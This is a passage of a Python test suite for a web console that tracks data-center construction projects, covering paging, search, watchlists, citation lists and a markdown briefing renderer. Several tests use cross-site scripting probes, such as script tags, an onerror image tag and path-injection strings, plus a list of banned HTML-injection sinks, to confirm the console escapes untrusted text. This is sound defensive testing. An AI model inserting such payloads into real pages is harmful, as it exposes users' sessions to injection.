        assert after["projects_watched"] == 0, "and it goes back"
    finally:
        httpd.shutdown()


def test_watch_all_refuses_a_value_that_is_not_a_boolean(seeded_db):
    """It decides which rows the server reads, so it takes true or false and
    nothing that has to be guessed at."""
    import threading
    from http.server import ThreadingHTTPServer

    _account(seeded_db, "alice@example.com")
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True).start()
    try:
        address = httpd.server_address
        _, alice = sign_in(address, email="alice@example.com")
        status, body = as_reader(
            address, alice, "/api/watch", "POST", {"action": "watch_all", "value": "yes"}
        )
        assert status == 400
        assert "true or false" in body["error"]
    finally:
        httpd.shutdown()


# --- the table asks the server ----------------------------------------------
#
# Everything below pins a behaviour that used to happen in the browser, over a
# payload holding every project. The move is only safe if the answers did not
# change with it: a reader who types the same query and gets different rows has
# caught the console lying, and nothing on screen would say which half was wrong.


@pytest.fixture
def many(tmp_path, migrated_copy):
    """Seventy projects, enough to page three times and to sort meaningfully."""
    path = migrated_copy(tmp_path / "many.db")
    engine, _ = init_db(path)
    states = ["WI", "OH", "TX", "VA", "ND"]
    with session_scope(engine) as session:
        for i in range(70):
            # Every row a distinct campus: `dedup_key` is company|locality|state,
            # so a shared city under a shared operator would merge them and the
            # page sizes below would be measuring the merge, not the paging.
            claims = {
                "name": f"Campus {i:02d}",
                "company": "Meta" if i % 3 == 0 else f"Operator {i % 7}",
                "city": f"Columbus {i}" if i % 3 == 0 else f"Town {i}",
                "state": states[i % len(states)],
                "phase": "construction" if i % 2 else "announced",
            }
            # Two thirds carry a capacity, so "nulls last" has something to say.
            if i % 3:
                claims["mw_planned"] = float(100 + i * 7)
            session_record = IngestRecord(
                project={k: claims[k] for k in ("company", "name", "city", "state")},
                sources=[
                    SourceRecord(
                        url=f"https://example.test/campus-{i}",
                        source_type="trade_press",
                        fetched_at=T0,
                        excerpt=f"Campus {i:02d} will draw {100 + i * 7} MW.",
                        claims=claims,
                        quotes={"mw_planned": f"will draw {100 + i * 7} MW"},
                    )
                ],
            )
            upsert_record(session, session_record)
        # One campus whose *name* carries a number, so "42" and "#42" cannot be
        # the same question by accident.
        upsert_record(
            session,
            IngestRecord(
                project={
                    "company": "Anchor Power",
                    "name": "Route 42 Campus",
                    "city": "Anchorage",
                    "state": "AK",
                },
                sources=[
                    SourceRecord(
                        url="https://example.test/route-42",
                        source_type="trade_press",
                        fetched_at=T0,
                        excerpt="Route 42 Campus is planned.",
                        claims={
                            "name": "Route 42 Campus",
                            "company": "Anchor Power",
                            "city": "Anchorage",
                            "state": "AK",
                        },
                    )
                ],
            ),
        )
    return path


@pytest.fixture
def paged(many):
    """A console over the seventy."""
    from http.server import ThreadingHTTPServer

    console = Console(many)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    thread = threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True)
    thread.start()
    try:
        yield httpd.server_address
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def test_the_table_arrives_thirty_rows_at_a_time(paged):
    """The first page is thirty rows and a count of the whole thing.

    `total` is the count for the filter, not for the page. The reader is told
    "30 of 70" and the scroll knows when to stop asking; a `total` that meant the
    page would make an infinite list that ends after one screen.
    """
    _status, page = request(paged, "/api/projects")
    assert len(page["rows"]) == 30
    assert page["total"] == 71
    assert page["offset"] == 0


def test_the_next_page_continues_rather_than_repeats(paged):
    """Two pages, no row on both, and the pair in one continuous order."""
    _status, first = request(paged, "/api/projects?sort=mw_planned&dir=desc")
    _status, second = request(paged, "/api/projects?sort=mw_planned&dir=desc&offset=30")

    ids_one = [r["id"] for r in first["rows"]]
    ids_two = [r["id"] for r in second["rows"]]
    assert len(ids_two) == 30
    assert not set(ids_one) & set(ids_two), "a row appeared on two pages"

    joined = [
        r["mw_planned"] for r in first["rows"] + second["rows"] if r["mw_planned"] is not None
    ]
    assert joined == sorted(joined, reverse=True), "the second page restarts the ordering"


def test_a_sorted_column_puts_its_empties_last_either_way(paged):
    """Ascending by capacity opens with the smallest figure somebody cited.

    Not with twenty-three dashes. This is the front end's old rule and the right
    one: an empty cell is not a small number, and sorting it as one buries the
    data under the gaps.
    """
    for direction in ("asc", "desc"):
        _status, page = request(paged, f"/api/projects?sort=mw_planned&dir={direction}&limit=200")
        values = [r["mw_planned"] for r in page["rows"]]
        filled = [v for v in values if v is not None]
        assert values[: len(filled)] == filled, f"an empty sorted before a figure ({direction})"
        assert filled == sorted(filled, reverse=direction == "desc")


def test_the_page_size_is_capped_and_a_bad_query_is_refused(paged):
    """A clamp where the caller still gets rows; a 400 where they would be lied to."""
    _status, page = request(paged, "/api/projects?limit=100000")
    assert len(page["rows"]) <= 200, "an unbounded limit reinstates the whole download"

    # A misspelled sort key must not fall back to a default. The header would say
    # "sorted by investment" over rows sorted by something else.
    assert request(paged, "/api/projects?sort=nonesuch")[0] == 400
    assert request(paged, "/api/projects?dir=sideways")[0] == 400
    assert request(paged, "/api/projects?offset=-1")[0] == 400
    assert request(paged, "/api/projects?offset=nope")[0] == 400


def test_search_narrows_word_by_word(paged):
    """Two words narrow rather than widen — every one of them has to appear."""
    _status, one = request(paged, "/api/projects?q=meta&limit=200")
    _status, two = request(paged, "/api/projects?q=meta%20columbus&limit=200")
    assert one["total"] > 0
    assert two["total"] <= one["total"]
    assert {r["id"] for r in two["rows"]} <= {r["id"] for r in one["rows"]}

    _status, none = request(paged, "/api/projects?q=meta%20nowhere&limit=200")
    assert none["total"] == 0


def test_a_hashed_number_is_the_id_and_a_bare_one_is_not(paged):
    """`#42` is the row. `42` is also a capacity, a year, and part of a name.

    The distinction was the front end's and is kept: a reader who knows the id
    can reach it past a name containing the same digits, and a reader typing a
    number they saw in a cell still finds the cell.
    """
    _status, exact = request(paged, "/api/projects?q=%2342")
    assert [r["id"] for r in exact["rows"]] == [42]

    _status, loose = request(paged, "/api/projects?q=42&limit=200")
    assert loose["total"] > 1, "a bare number should still be a substring match"
    assert 42 in {r["id"] for r in loose["rows"]}
    assert "Route 42 Campus" in {r["name"] for r in loose["rows"]}


def test_a_wildcard_in_the_query_is_a_character_and_not_a_wildcard(paged):
    """`%` typed into the box means the character. Unescaped it matches everything,
    and the table quietly returns rows containing nothing the reader typed."""
    _status, page = request(paged, "/api/projects?q=%25&limit=200")
    assert page["total"] == 0


def test_the_obstacle_filters_ask_about_open_risks(server):
    """A resolved permitting fight is history, not a current permitting risk."""
    address, _ = server
    _status, all_rows = request(address, "/api/projects")
    assert all_rows["total"] == 1

    _status, filtered = request(address, "/api/projects?risk=nonesuch")
    assert filtered["total"] == 0
    _status, filtered = request(address, "/api/projects?severity=blocking")
    assert filtered["total"] in (0, 1)


def test_quoted_only_keeps_the_rows_whose_figures_are_quoted(server, seeded_db):
    """The one filter that cannot be a WHERE clause, and it must still be exact.

    Provenance is derived from a project's sources every time it is asked for —
    there is no column to compare — so this is computed and memoised. The risk of
    a set computed separately from the rows is that it stops agreeing with the
    tiers the same rows display, so it is checked against them here.
    """
    address, _ = server
    _status, listing = request(address, "/api/projects?limit=200")
    unquoted = {"unconfirmed", "inferred", "defaulted"}
    expected = set()
    for row in listing["rows"]:
        tiers = [
            (row["prov"].get(f) or {}).get("tier") or "reported"
            for f in TRACKED_FIELDS
            if row.get(f) not in (None, "")
        ]
        if not any(t in unquoted for t in tiers):
            expected.add(row["id"])

    _status, quoted = request(address, "/api/projects?quoted=1&limit=200")
    assert {r["id"] for r in quoted["rows"]} == expected
    assert quoted["total"] == len(expected)


def test_a_suspected_delay_reaches_the_table_the_index_and_the_page(server, seeded_db):
    """One answer, three routes: the filter, the light index and the project page.

    The index is cached until the database changes, and against the day, so the
    commit below is also what makes the next read recompute it.
    """
    from sqlalchemy import select

    from tracker.db import open_db
    from tracker.models import Project, Source

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        project = session.scalars(select(Project)).one()
        project.expected_online = dt.date(2020, 1, 1)
        project.expected_online_precision = "year"
        project.golive_checked_at = dt.datetime(2021, 1, 5)
        # A date a source states in words the gate verified (`facts.stated`).
        session.add(
            Source(
                project_id=project.id,
                url="https://news.test/the-date",
                source_type="trade_press",
                claims='{"expected_online": "2020-01-01"}',
                fields="expected_online",
            )
        )

    address, _ = server
    _status, page = request(address, "/api/projects?delayed=1")
    assert page["total"] == 1
    delay = page["rows"][0]["suspected_delay"]
    assert delay["stated"] == "2020" and delay["due"] == "2020-12-31"

    _status, data = request(address, "/api/dataset")
    assert data["projects"][0]["suspected_delay"] == delay
    _status, payload = request(address, f"/api/project?id={page['rows'][0]['id']}")
    assert payload["project"]["suspected_delay"] == delay

    status, ordered = request(address, "/api/projects?sort=days_late&dir=desc")
    assert status == 200 and ordered["sort"] == "days_late"


def test_the_shell_payload_carries_no_per_project_detail(server):
    """What made the console slower with every ingest.

    Nine point seven kilobytes of wire per project, two thirds of it detail no
    list view can show, all of it required to land before the first row could be
    drawn. The index that remains is what the maps need, and a row of it should
    stay small enough that four hundred of them are not a download.
    """
    address, _ = server
    _status, data = request(address, "/api/dataset")
    listed = data["projects"][0]
    for absent in ("sources", "events", "blocks", "parties", "prov", "standing", "claims_by_field"):
        assert absent not in listed, f"{absent} is back in the shell payload"
    assert len(json.dumps(listed)) < 1500, "an index row has grown into a project"
    assert "capex" not in data, "the rollup is the costliest read and one view of six reads it"


def test_the_shell_payload_does_not_say_where_the_database_is(server, seeded_db):
    """`/api/dataset` sent every reader the host's absolute database path.

    Nothing in the page read it. Behind a tunnel that was a stranger with an
    account learning the host's directory layout — its user name, among other
    things — for no benefit. The terminal interface still gets it: `build()` runs
    in-process on the machine the path describes.
    """
    from tracker.db import open_db, session_scope
    from tracker.webui.dataset import build

    address, _ = server
    _status, _headers, body = raw(address, "/api/dataset")
    assert "db" not in json.loads(body)
    assert seeded_db.parent.name not in body, "the path is in there under another name"

    with session_scope(open_db(seeded_db), commit=False) as session:
        assert build(session, db_path=str(seeded_db), schema_version=1)["db"] == str(seeded_db)


def test_the_citations_list_is_publishers_until_one_is_opened(server):
    """A count per outlet at rest; the articles when a card is expanded.

    Shipping every article so that one card can be opened is the mistake this
    whole change is undoing, one level down: measured on a 437-project fleet it
    is 1.25 MB to show what a click needs 40 KB of.

    Grouped by the registrable domain the CLI prints, rather than by the
    browser's old "last two labels" rule — which turned `bbc.co.uk` into `co.uk`
    and attached the measured record to the wrong host.
    """
    address, _ = server
    status, payload = request(address, "/api/articles")
    assert status == 200
    assert payload["totals"]["articles"] >= 1
    listing = {g["host"]: g for g in payload["publishers"]}
    assert "microsoft.com" in listing
    entry = listing["microsoft.com"]
    assert isinstance(entry["articles"], int) and entry["articles"] >= 1
    assert entry["loaded"] is None, "the resting list carries counts, not articles"

    _status, opened = request(address, "/api/articles?host=microsoft.com")
    group = next(g for g in opened["publishers"] if g["host"] == "microsoft.com")
    assert len(group["loaded"]) == entry["articles"]
    article = group["loaded"][0]
    assert article["url"] and article["publisher"] == "microsoft.com"
    assert article["projects"] and article["projects"][0]["id"]
    # Not the sentences, the excerpt or the claims blob: none is drawn in a list, and
    # together they are most of a source row.
    assert not {"quotes", "excerpt", "claims"} & set(article)


def _articles(db, count: int) -> None:
    """`count` articles on wire.example, one a day, each citing Fairwater; the first of
    them cited by a second campus as well, which is one article still."""
    from sqlalchemy import select

    from tracker.db import open_db
    from tracker.models import Project, Source

    with session_scope(open_db(db, readonly=False)) as session:
        first = session.scalars(select(Project)).one()
        other = Project(
            name="Annex", company="Microsoft", city="Racine", state="WI",
            dedup_key="microsoft|city:racine|WI", phase="announced", confidence=1,
        )  # fmt: skip
        session.add(other)
        session.flush()
        for n in range(count):
            for project in (first, other) if n == 0 else (first,):
                session.add(
                    Source(
                        project_id=project.id,
                        url=f"https://wire.example/story-{n:03}",
                        source_type="trade_press",
                        published_at=T0 + dt.timedelta(days=n),
                        fetched_at=T0,
                        excerpt=f"The {project.name} campus, story {n}: 50% leased.",
                        fields="city" if project is other else "mw_planned",
                        quotes=json.dumps(
                            {"city": "in the city of Racine"}
                            if project is other
                            else {"mw_planned": f"story {n} says 900 MW"}
                        ),
                    )
                )


def test_a_search_sends_a_hundred_articles_and_says_how_many_there_are(server, seeded_db):
    """The box searches as it is typed, and one letter brought back all 20,445 articles
    matching it: 26 MB, 5 MB of it on the wire (2026-12-23)."""
    from tracker.webui.dataset import SEARCH_SHOWN

    _articles(seeded_db, 130)
    address, _ = server
    _status, found = request(address, "/api/articles?q=WIRE.example")
    assert found["totals"]["matched"] == 130 and found["totals"]["shown"] == SEARCH_SHOWN == 100
    [group] = found["publishers"]
    assert group["host"] == "wire.example" and len(group["loaded"]) == group["articles"] == 100
    sent = {a["url"] for a in group["loaded"]}
    assert "https://wire.example/story-129" in sent, "the newest are the ones sent"
    assert "https://wire.example/story-029" not in sent
    assert not {"quotes", "excerpt"} & set(group["loaded"][0])

    # Fewer than the limit: all of them, and the count says so.
    _status, few = request(address, "/api/articles?q=story-12")
    assert few["totals"]["matched"] == few["totals"]["shown"] == 10
    # Every campus an article is cited by, whichever citation's words matched.
    _status, one = request(address, "/api/articles?q=Annex+campus")
    [article] = one["publishers"][0]["loaded"]
    assert len(article["projects"]) == 2
    # A wildcard is a character here too: "50%" is in every excerpt, "5%0" in none.
    assert request(address, "/api/articles?q=story+1:+50%25")[1]["totals"]["matched"] == 1
    assert request(address, "/api/articles?q=5%250")[1]["totals"]["matched"] == 0


def test_an_article_is_counted_once_however_many_campuses_cite_it(server, seeded_db):
    """Counted as citations the page said 25,931 articles where there are 20,448, and
    named census.gov the publisher read most: one page, cited by 1,612 campuses."""
    from sqlalchemy import select

    from tracker.db import open_db
    from tracker.models import Project, Source

    _articles(seeded_db, 3)
    with session_scope(open_db(seeded_db, readonly=False)) as session:
        # A copy elsewhere, whose address names the publisher and is not theirs.
        session.add(
            Source(
                project_id=session.scalars(select(Project.id)).first(),
                url="https://mirror.test/wire.example/story-000",
                source_type="general_media",
                fetched_at=T0,
            )
        )
    address, _ = server
    _status, rest = request(address, "/api/articles")
    listing = {g["host"]: g["articles"] for g in rest["publishers"]}
    assert listing == {"wire.example": 3, "microsoft.com": 1, "mirror.test": 1}
    assert rest["totals"]["articles"] == 5 and rest["totals"]["matched"] is None
    assert {g["host"]: g["last_at"][:10] for g in rest["publishers"]}[
        "wire.example"
    ] == "2026-01-12"
    [opened] = request(address, "/api/articles?host=wire.example")[1]["publishers"]
    assert len(opened["loaded"]) == listing["wire.example"]


def test_opening_an_article_brings_the_sentence_behind_each_field(server, seeded_db):
    """The panel beside an article shows them, and never did: they were sent as text it
    could not read, on every article of every list."""
    _articles(seeded_db, 1)
    address, _ = server
    status, answer = request(address, "/api/articles?url=https%3A%2F%2Fwire.example%2Fstory-000")
    article = answer["article"]
    assert status == 200 and len(article["projects"]) == 2
    assert article["fields"] == "mw_planned,city", "what each campus's citation of it supports"
    assert article["quotes"] == {
        "mw_planned": "story 0 says 900 MW",
        "city": "in the city of Racine",
    }
    assert article["excerpt"].startswith("The Fairwater campus")
    assert request(address, "/api/articles?url=https%3A%2F%2Felsewhere.example%2F")[0] == 404


def test_the_sources_page_says_the_first_hundred_of_how_many():
    """And reads only what the routes above send."""
    page = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    assert '`The first ${totals.shown} of ${plural(totals.matched, "article")} that match' in page
    assert "sources?.deciding" in page and "sources?.top" not in page
    assert "/api/articles?url=${encodeURIComponent(url)}" in page


def test_searching_the_citations_reaches_inside_the_articles(server):
    """The browser's filter read the excerpt, so this has to as well.

    A search that silently stopped looking somewhere would be the worst kind of
    regression here: it returns rows, they are all correct, and the ones it can
    no longer see are invisible by definition.
    """
    address, _ = server
    _status, by_host = request(address, "/api/articles?q=microsoft")
    assert by_host["totals"]["matched"] >= 1
    assert by_host["publishers"][0]["loaded"], "a search result must arrive expanded"

    # "will draw 900" is in the stored excerpt and in no URL and no host. A plain
    # substring, as the browser's article filter was — not the word-AND the
    # project table uses, because this box says "publisher or URL" and a reader
    # pasting a phrase from an article expects to find that article.
    _status, by_excerpt = request(address, "/api/articles?q=will+draw+900")
    assert by_excerpt["totals"]["matched"] == 1, "the excerpt must be searched"
    assert by_excerpt["publishers"][0]["host"] == "microsoft.com"

    _status, split = request(address, "/api/articles?q=900+will")
    assert split["totals"]["matched"] == 0, "a substring is not a bag of words"

    _status, nothing = request(address, "/api/articles?q=nosuchpublisher")
    assert nothing["totals"]["matched"] == 0
    assert nothing["publishers"] == []


# --- The briefing's markdown, and the rule that survived it ------------------
#
# The panel renders a model's prose. That string is written out of articles
# fetched from the open web, which makes it the least trustworthy text on the
# page: anything turning it into markup is an injection path running from someone
# else's site, through the extraction pipeline, into a console that holds an
# operator's session.
#
# The renderer grew from four constructs to headings, tables, nested lists, quotes
# and fenced code when the prompt started asking for an analytical briefing. The
# growth is the risk — the easy way to support markdown is to hand a string to a
# library and set `innerHTML`, and that is precisely the shape this must not have.


def test_the_briefing_renderer_never_reaches_for_innerhtml():
    """Growing the markdown subset must never become "parse it and assign HTML".

    Every branch has to emit a React element or a string, so a `<script>` in a
    briefing renders as characters. This is the one property the panel cannot
    trade for features, and it is cheap to pin.
    """
    source = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    for banned in ("dangerouslySetInnerHTML", "innerHTML", "outerHTML", "insertAdjacentHTML"):
        assert banned not in source, f"app.js reaches for {banned}"


def test_the_briefing_renderer_flattens_links():
    """A clickable destination chosen by a model reading an untrusted page is a
    phishing surface. The citations under the panel are the real links and they
    come from the database."""
    source = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    assert r"\[([^\]]*)\]\((?:[^()]|\([^()]*\))*\)" in source, "the link-flattening rule is gone"
    assert "<a " not in source.split("function renderMarkdown")[0].split("const MD_INLINE")[-1]


def _node() -> str | None:
    import shutil

    return shutil.which("node")


def _parse_markdown(document: str):
    """Run the console's own block parser under node, and hand back its output.

    The parser is the riskiest new code in the panel and there is no JS test
    harness in this repo, so it is exercised where it actually runs rather than
    reimplemented in Python — a second copy of the rules would pass while the
    shipped one was wrong.
    """
    import json
    import subprocess
    import tempfile
    from pathlib import Path

    source = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    start = source.index("const MD_INLINE =")
    end = source.index("function mdRender(")
    with tempfile.TemporaryDirectory() as tmp:
        module = Path(tmp) / "parser.mjs"
        # `mdInline` needs the templating tag; the block parser does not touch it.
        module.write_text(
            "const html = (s, ...v) => ({ s, v });\n"
            + source[start:end]
            + "\nexport { mdBlocks };\n",
            encoding="utf-8",
        )
        runner = Path(tmp) / "run.mjs"
        runner.write_text(
            f"import {{ mdBlocks }} from {json.dumps(module.as_uri())};\n"
            "let input = '';\n"
            "process.stdin.on('data', (d) => (input += d));\n"
            "process.stdin.on('end', () => "
            "process.stdout.write(JSON.stringify(mdBlocks(JSON.parse(input).split('\\n')))));\n",
            encoding="utf-8",
        )
        done = subprocess.run(
            [_node(), str(runner)],
            input=json.dumps(document),
            capture_output=True,
            text=True,
            timeout=60,
        )
    assert done.returncode == 0, done.stderr
    return json.loads(done.stdout)


needs_node = pytest.mark.skipif(_node() is None, reason="node is not installed")


@needs_node
def test_a_script_tag_in_a_briefing_stays_text():
    """The injection path, tested at the parser rather than asserted about it."""
    blocks = _parse_markdown("<script>alert(1)</script>\n\n<img src=x onerror=alert(1)>")
    assert all(b["type"] == "p" for b in blocks)
    assert blocks[0]["text"] == "<script>alert(1)</script>"


@needs_node
def test_the_parser_reads_the_shape_the_prompt_asks_for():
    """Headings, a table with alignment, nested lists and a quote — the four the
    analytical briefing is built from."""
    blocks = _parse_markdown(
        "Opening prose.\n\n"
        "## Read of the build\n\n"
        "| Track | Reached |\n| --- | ---: |\n| Power | nothing |\n\n"
        "## What would move it\n\n"
        "1. An interconnection agreement\n"
        "   - the queue runs years\n"
        "2. A named tenant\n\n"
        "> The capacity is not cited.\n"
    )
    kinds = [b["type"] for b in blocks]
    assert kinds == ["p", "h", "table", "h", "list", "quote"]

    table = blocks[2]
    assert table["head"] == ["Track", "Reached"]
    assert table["align"] == ["left", "right"]
    assert table["rows"] == [["Power", "nothing"]]

    ordered = blocks[4]
    assert ordered["ordered"] is True
    nested = ordered["items"][0]["children"][0]
    assert nested["ordered"] is False
    assert nested["items"][0]["text"] == "the queue runs years"


@needs_node
def test_a_rule_under_a_paragraph_is_not_mistaken_for_a_table():
    """`---` is both a horizontal rule and a table's alignment row. The divider is
    only ever tested against the line following a candidate header, so a rule
    under ordinary prose stays a rule."""
    blocks = _parse_markdown("Opening prose.\n---\nMore prose.")
    assert [b["type"] for b in blocks] == ["p", "hr", "p"]


@needs_node
def test_a_half_written_briefing_renders_what_arrived():
    """Every frame of a stream is a partial document, and none of them may render
    as a blank panel — a briefing that appears to vanish mid-write reads as a
    crash."""
    for cut in ("## Read of the b", "| Track | Reach", "```\nlet x =", "- **Power"):
        assert _parse_markdown(cut), f"{cut!r} rendered nothing"


# --- the email ledger on the page, and the Monitor page ------------------------


def test_monitor_lists_every_recent_blocker_on_the_readers_projects(reader):
    """The page the morning email links to: each followed project, its open
    obstacles, and the milestone that would clear the blocked track."""
    address, _console, cookie, _id = reader
    as_reader(address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"})

    status, body = as_reader(address, cookie, "/api/monitor")
    assert status == 200
    [project] = body["projects"]
    assert project["company"] == "Microsoft"
    assert [b["category"] for b in project["blockers"]] == ["transmission"]
    assert project["signposts"][0]["track"] == "power"
    assert project["signposts"][0]["blocked"] is True
    assert body["counts"]["blocked"] == 1
    assert body["last_email"] is None, "nothing has been emailed yet"
    # The list is edited on this page now, so it rides along.
    assert [w["entry"] for w in body["watchlist"]] == ["Microsoft"]
    assert body["allow_watch"] is True

    # The old name still answers, for a tab running the bundle from before.
    status, old = as_reader(address, cookie, "/api/watch-for")
    assert status == 200 and old["projects"] == body["projects"]


def test_monitor_is_empty_for_a_reader_following_nothing(reader):
    address, _console, cookie, _id = reader
    status, body = as_reader(address, cookie, "/api/monitor")
    assert status == 200
    assert body["projects"] == [] and body["counts"]["projects"] == 0


def test_updates_say_what_was_emailed_and_when(reader, seeded_db):
    """ "New since your last email" is the mailer's own record, not a guess."""
    from tracker import notify
    from tracker.db import open_db, session_scope

    address, _console, cookie, _id = reader
    as_reader(address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"})

    _status, before = as_reader(address, cookie, "/api/updates?days=36500")
    assert before["last_email"] is None
    assert before["watch"]["blockers"] == 1
    assert all(s["emailed"] is False for s in before["signals"])

    class Recorder:
        def send(self, *, to, subject, html_body, text_body, idempotency_key=None):
            return "msg_1"

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        notify.send_all(session, transport=Recorder(), sleep=lambda _s: None, force=True)

    _status, after = as_reader(address, cookie, "/api/updates?days=36500")
    assert after["last_email"] is not None
    assert after["last_email"]["kind"] in ("updates", "quiet")


def test_monitor_still_answers_once_the_reader_has_been_emailed(reader, seeded_db):
    """The page read the last email's time after its read session had closed, and
    a read session rolls back on the way out, expiring the row: it answered 500 to
    everyone the morning email had reached, and only to them."""
    from tracker import notify
    from tracker.db import open_db, session_scope

    address, _console, cookie, _id = reader
    as_reader(address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"})

    class Recorder:
        def send(self, *, to, subject, html_body, text_body, idempotency_key=None):
            return "msg_1"

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        notify.send_all(session, transport=Recorder(), sleep=lambda _s: None, force=True)

    status, body = as_reader(address, cookie, "/api/monitor")
    assert status == 200, body
    assert body["last_email"] is not None
    assert body["projects"][0]["company"] == "Microsoft"


# --- watching one exact project, by its button ---------------------------------


def test_the_star_watches_exactly_that_project(reader):
    """`project_id` on POST /api/watch is the button on a Projects row or a
    project's page. It covers that row and no other, and GET /api/watch is what
    every star reads to draw itself."""
    address, _console, cookie, _id = reader
    _status, data = as_reader(address, cookie, "/api/dataset")
    target = data["projects"][0]["id"]

    status, body = as_reader(
        address, cookie, "/api/watch", "POST", {"action": "add", "project_id": target}
    )
    assert status == 200 and body["created"] is True
    [entry] = body["watchlist"]
    assert entry["project_id"] == target and entry["project_ids"] == [target]

    _status, state = as_reader(address, cookie, "/api/watch")
    assert state["exact"] == [target] and state["watched"] == [target]

    # Pressed again, it stops.
    status, body = as_reader(
        address, cookie, "/api/watch", "POST", {"action": "remove", "project_id": target}
    )
    assert status == 200 and body["removed"] is True and body["watchlist"] == []
    _status, state = as_reader(address, cookie, "/api/watch")
    assert state["exact"] == [] and state["watched"] == []


def test_a_company_watch_covers_a_row_without_making_it_exact(reader):
    """The star shows "watching via Microsoft" and cannot turn it off: the entry is
    the company's, and it is removed on Monitor."""
    address, _console, cookie, _id = reader
    as_reader(address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"})
    _status, state = as_reader(address, cookie, "/api/watch")
    assert state["watched"] and state["exact"] == []
    assert set(state["via"].values()) == {"Microsoft"}


def test_the_star_refuses_what_is_not_a_project_id(reader):
    address, _console, cookie, _id = reader
    for bad in ("12", True, 1.5):
        status, _body = as_reader(
            address, cookie, "/api/watch", "POST", {"action": "add", "project_id": bad}
        )
        assert status == 400, bad
    status, body = as_reader(
        address, cookie, "/api/watch", "POST", {"action": "add", "project_id": 999999}
    )
    assert status == 400 and "no project" in body["error"]


def test_nobody_signed_in_has_no_stars(server):
    address, _ = server
    status, body = request(address, "/api/watch")
    assert status == 200
    assert body["allow_watch"] is False and body["watched"] == []


def test_an_old_watch_for_link_signed_out_lands_on_monitor_after_sign_in(reader):
    """Every email sent before the rename links to /watch-for, and whoever clicks
    one is usually signed out. It used to 404 on the published console."""
    address, _console, _cookie, _id = reader
    status, headers, _body = raw(address, "/watch-for")
    assert status in (302, 303, 307)
    assert headers["Location"] == "/signin?next=/monitor"


# --- company pages, a project's citations page, the reader's manners ---------


def test_a_company_has_its_own_page(server):
    """A watchlist entry like "Microsoft" led nowhere; now it leads here."""
    address, _ = server
    status, body = request(address, "/companies/microsoft")
    assert status == 200
    assert 'window.DC_VIEW="company"' in body
    assert 'window.DC_COMPANY="microsoft"' in body


def test_the_company_route_answers_with_its_campuses(server):
    address, _ = server
    status, company = request(address, "/api/company?slug=microsoft")
    assert status == 200
    assert company["name"] == "Microsoft"
    assert [p["name"] for p in company["projects"]] == ["Fairwater"]
    assert company["projects"][0]["via"] == "operator"
    assert company["totals"]["projects"] == 1
    assert company["states"] == [["WI", 1]]
    assert company["domain"] == "microsoft.com"
    # Counted from the console's cached capex rollup, so it is Microsoft's Capex row.
    _status, capex = request(address, "/api/capex")
    row = next(p for p in capex["positions"] if p["key"] == "microsoft")
    assert company["totals"]["mw_planned"] == row["mw_planned"] == 900.0
    assert company["totals"]["counting"]["capex_row"]["mw_planned"] == 900.0
    assert company["projects"][0]["counted"]["status"] == "counted"
    # Nobody is signed in on this console, so there is no watch to offer.
    assert company["watching"] is False


def test_a_company_nobody_builds_for_is_a_404(server):
    address, _ = server
    assert request(address, "/api/company?slug=nobody-at-all")[0] == 404
    assert request(address, "/api/company?slug=Not_A_Slug")[0] == 400


def _new_contractor(db_path, *, name="Turner Construction", role="contractor"):
    """A citation read two days ago naming a new party on Fairwater."""
    from tracker.db import open_db
    from tracker.ingest.records import PartyRecord
    from tracker.models import utcnow

    with session_scope(open_db(db_path, readonly=False)) as session:
        upsert_record(
            session,
            IngestRecord(
                project={
                    "company": "Microsoft",
                    "name": "Fairwater",
                    "city": "Mount Pleasant",
                    "state": "WI",
                },
                sources=[
                    SourceRecord(
                        url=f"https://example.test/{role}",
                        source_type="trade_press",
                        fetched_at=utcnow() - dt.timedelta(days=2),
                        excerpt=f"{name} is the {role}.",
                        claims={"name": "Fairwater", "company": "Microsoft"},
                        parties=[PartyRecord(name=name, role=role, quote=f"{name} is the {role}.")],
                    )
                ],
            ),
        )


def test_newly_named_suppliers_have_their_own_route(server, seeded_db):
    """The Updates page's section: every campus, one entry per company, each campus
    with its role, date, sentence and source. Cached, so a new commit must show."""
    address, _ = server
    status, before = request(address, "/api/new-parties")
    assert status == 200 and before["days"] == 30 and before["parties"] == []

    _new_contractor(seeded_db)
    _new_contractor(seeded_db, name="WE Energies", role="utility")
    status, body = request(address, "/api/new-parties?days=7")
    assert status == 200 and body["days"] == 7
    names = [p["name"] for p in body["parties"]]
    assert names == ["Turner Construction", "WE Energies"], "one day, so by name"
    (campus,) = body["parties"][0]["campuses"]
    assert campus["name"] == "Fairwater" and campus["role"] == "contractor"
    assert campus["quote"] == "Turner Construction is the contractor."
    assert campus["url"] == "https://example.test/contractor"
    assert campus["new_campus"] is False, "Fairwater was first cited in January"

    _status, only = request(address, "/api/new-parties?days=7&role=utility")
    assert [p["name"] for p in only["parties"]] == ["WE Energies"]
    for bad in ("days=0", "days=soon", "days=400", "role=landlord"):
        assert request(address, f"/api/new-parties?{bad}")[0] == 400, bad

    # The company page carries the same list for its own campuses, itself left out.
    _status, company = request(address, "/api/company?slug=microsoft")
    listed = [p["name"] for p in company["new_parties"]["parties"]]
    assert "Turner Construction" in listed and "Microsoft" not in listed


def test_a_company_path_cannot_inject_script_into_the_shell(server):
    """Same rule as the project path: only a slug can reach the interpolation."""
    address, _ = server
    for attack in (
        '/companies/x"></script><script>alert(1)</script>',
        "/companies/x;alert(1)",
        "/companies/X",
        "/companies/-x",
        "/companies/x/y",
    ):
        status, body = request(address, attack)
        assert status == 404, attack
        assert "window.DC_COMPANY" not in str(body), attack


def test_a_projects_citations_have_their_own_page(server):
